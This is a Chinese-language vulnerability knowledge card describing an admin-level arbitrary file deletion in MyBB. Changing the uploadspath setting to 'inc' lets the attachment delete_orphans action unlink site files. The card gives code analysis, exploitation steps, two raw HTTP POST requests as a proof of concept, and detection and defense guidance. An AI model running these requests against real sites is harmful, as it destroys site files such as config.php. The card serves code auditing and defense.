---
id: web-generic-file-inclusion-mybb-uploadspath-orphaned-files-unlink-delete
title: MyBB 后台把 uploadspath 设置改为任意相对目录 + 附件删除 orphaned_files[] 拼接 unlink：站内任意文件删除（install/lock 除外）
type: scenario
domain: web
path: web/generic/file-inclusion
technique: admin-settings-uploadspath-orphaned-files-unlink-delete
tags:
- php
- mybb
- cms
- arbitrary-file-delete
- unlink
- admin
- code-audit
- settings
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1232
  verified_at: '2026-12-14T07:55:58+08:00'
  notes: 已对照原文全文与18张截图核对：attachments.php删除入口、uploadspath仅拒绝://、realpath+install/lock特判、改包orphaned_files[]删除inc/config1.php演示均与原文一致；前置需管理员会话且inc/settings.php可写，原文未给受影响版本区间故不填
url: /docs/web/generic/file-inclusion/web-generic-file-inclusion-mybb-uploadspath-orphaned-files-unlink-delete/
draft: false
kb_aliases:
- MyBB 任意文件删除
- uploadspath 设置 unlink
- orphaned_files 删除任意文件
- delete_orphans 文件删除
- 后台配置路径作为 unlink 基路径
- 附件孤立文件批量删除
---

## 一句话结论

MyBB 后台 `config-settings` 的 `action=change` 分支允许管理员把 `uploadspath` 改成任意相对目录（仅拒绝含 `://` 的值），而 `forum-attachments` 的 `action=delete_orphans` 分支把 POST 的 `orphaned_files[]` 逐个拼到 `MYBB_ROOT.uploadspath."/".file` 后直接 `unlink()`；把 uploadspath 设为 `inc` 再提交 `orphaned_files[]=config.php`，即可删除站点根目录内除 `install/lock` 以外的任意文件（演示中删除的是 inc/config1.php 副本）。

## 原理

- **删除入口**：`admin/modules/forum/attachments.php` 中 `if($mybb->input['action']=="delete_orphans" && $mybb->request_method=="post")`，要求 `orphaned_files` 为数组，`foreach` 取出每个 `$file`：
  - `$file = str_replace("..", "", $file)`（只是把 `..` 删掉，防止目录穿越）；
  - `$path = MYBB_ROOT.$mybb->settings['uploadspath']."/".$file`；`$real_path = realpath($path)`；
  - `if($real_path === false || strpos(str_replace('\\','/',$real_path), str_replace('\\','/',MYBB_ROOT)) !== 0) continue;`（限制在站点根目录内）；
  - 额外硬白名单：`$real_path == realpath(MYBB_ROOT.'install/lock')` 时跳过，install.lock 删不掉；
  - 最后 `if(!@unlink(MYBB_ROOT.$mybb->settings['uploadspath']."/".$file))` 执行删除。
- **基路径可控**：`admin/modules/config/settings.php` 的 `action=change` 分支把 POST `upsetting` 数组按 name 写入 settings 表（`$db->update_query("settings", array('value'=>...), "name=...")`）；对 `uploadspath` 等路径字段的校验只有 `strpos($value, '://') !== false` 时 unset，即仅禁止远程 URL，允许任意相对路径（如 `inc`、`.`、`admin`）。
- **为什么成立**：`..` 过滤只作用于 file 参数，但 unlink 的基路径 uploadspath 本身由攻击者（管理员会话）控制，不需要 `..` 就能把基路径指向任意站内目录；file 参数前的多余 `/` 只是拼接成 `inc////config.php` 这类路径，realpath 归一化后仍落在目标目录。`realpath+strpos` 与 install/lock 特判把影响限制在“站点根目录内、install/lock 除外”。
- **前置**：需要管理员会话（后台功能），且 `inc/settings.php` 对 Web 进程可写（settings 修改会写该文件，否则报错）。

## 触发条件

- 目标为 MyBB（文章审计的 1.8 代码线），攻击者持有后台管理员会话（含 my_post_key）。
- `inc/settings.php` 可写（settings 页面正常保存即满足）。
- 删除目标位于 MYBB_ROOT 内且不是 `install/lock`。

## 利用步骤

1. 登录后台，先发布帖子并上传一个附件（任意文件，用于让附件管理页有可操作对象/构造删除请求）。
2. 访问 `admin/index.php?module=config-settings&action=change`，抓包把 `upsetting[uploadspath]` 改为目标目录（如 `inc`），携带 `my_post_key` 提交，settings 表与 inc/settings.php 被更新。
3. 访问 `admin/index.php?module=forum-attachments` 查询附件，勾选后点删除并抓包。
4. 改包：`action=delete_orphans`，追加 `&orphaned_files[]=config.php`（演示用 `config1.php` 副本，避免直接破坏站点），POST 发送。
5. 服务端 unlink 命中 `MYBB_ROOT/inc/config.php`（或所设基路径下的目标文件）；install/lock 被特判保护。

## PoC

```http
# 1) 改 uploadspath 为 inc（需管理员 Cookie 与 my_post_key，其余 upsetting 字段按页面原值带回）
POST /mybb/admin/index.php?module=config-settings&action=change HTTP/1.1
Content-Type: application/x-www-form-urlencoded

my_post_key=<token>&upsetting[uploadspath]=inc&upsetting[avataruploadpath]=./uploads/avatars&...

# 2) 触发删除：action 必须是 delete_orphans，file 相对 uploadspath 拼接
POST /mybb/admin/index.php?module=forum-attachments&action=delete_orphans HTTP/1.1
Content-Type: application/x-www-form-urlencoded

my_post_key=<token>&orphaned_files[]=config1.php
```

## 变体与关联

- 同一 settings 写入原语可改 `avataruploadpath`、cdn 路径等字段，把其它以 settings 路径为基路径的文件操作（上传/包含/删除）重定向到任意相对目录；与 [[web-php-file-inclusion-mybb-avatar-uploadpath-language-include-rce]] 共用“后台改 uploadspath/avataruploadpath 且只过滤 `://`”这一前置原语，但该卡落点是写文件+语言包含 RCE，本卡落点是 unlink 删除，sink 不同。
- 删除入口变体：其它以 `$mybb->settings['uploadspath']` 为基路径的附件/孤立文件清理功能；若目标站无法改 settings，可寻找其它能写 settings 表的入口（如 SQLi、插件）。
- 同类“基路径可控 + unlink”模式见目录内其它 CMS 任意删除卡（如 [[web-generic-file-inclusion-cms-image-url-second-order-unlink-delete]]），区别是本卡不依赖路径穿越，而是先篡改配置基路径。

## 检测与防御

- 检测：后台 `config-settings` 请求把 `uploadspath`/`avataruploadpath` 等路径字段改为非默认值（尤其 `inc`、`.`、`admin`）；随后 `forum-attachments&action=delete_orphans` 请求的 `orphaned_files[]` 指向非上传目录文件；管理员操作日志与文件审计中 inc/config.php 等核心文件被删除。
- 防御：对 settings 中的路径字段做白名单/规范化校验（禁止指向代码、配置目录）；unlink 前校验目标必须位于真实上传目录内；install/lock 之外的核心文件增加完整性监控；限制管理员账号与后台暴露面。
